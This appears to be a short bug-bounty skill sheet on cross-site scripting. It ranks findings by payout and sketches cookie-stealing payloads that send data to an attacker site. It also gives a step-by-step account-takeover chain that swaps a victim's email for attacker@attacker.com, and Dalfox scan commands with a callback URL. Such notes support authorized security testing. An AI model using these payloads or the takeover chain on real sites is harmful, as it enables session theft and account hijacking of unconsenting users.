# Skill: XSS (Cross-Site Scripting)

## What Pays vs What Doesn't
Stored XSS on user-visible content that steals session cookies - ATO chain PAYS
XSS in admin panel - PAYS
XSS in email/notification that fires when admin reads it - PAYS
Self-XSS (only you can trigger it) - DOES NOT PAY
Reflected XSS on pages with no sensitive state - LOW PAY

## Context-Aware Payloads

### HTML Context
document.location to attacker site with cookie
img src=x onerror fetch to attacker
svg onload new Image src

### JavaScript Context
'-alert(1)-'

## XSS to ATO Chain
1. Steal session cookie with document.location redirect
2. If HttpOnly, steal CSRF token via fetch
3. Use stolen CSRF token to change email to attacker@attacker.com
4. Request password reset to attacker email
5. Full account takeover complete

## Dalfox Automation
dalfox url TARGET_URL -b COLLABORATOR_URL
dalfox file urls.txt -b COLLABORATOR_URL --output results.txt
waybackurls target.com | grep = | dalfox pipe -b COLLABORATOR_URL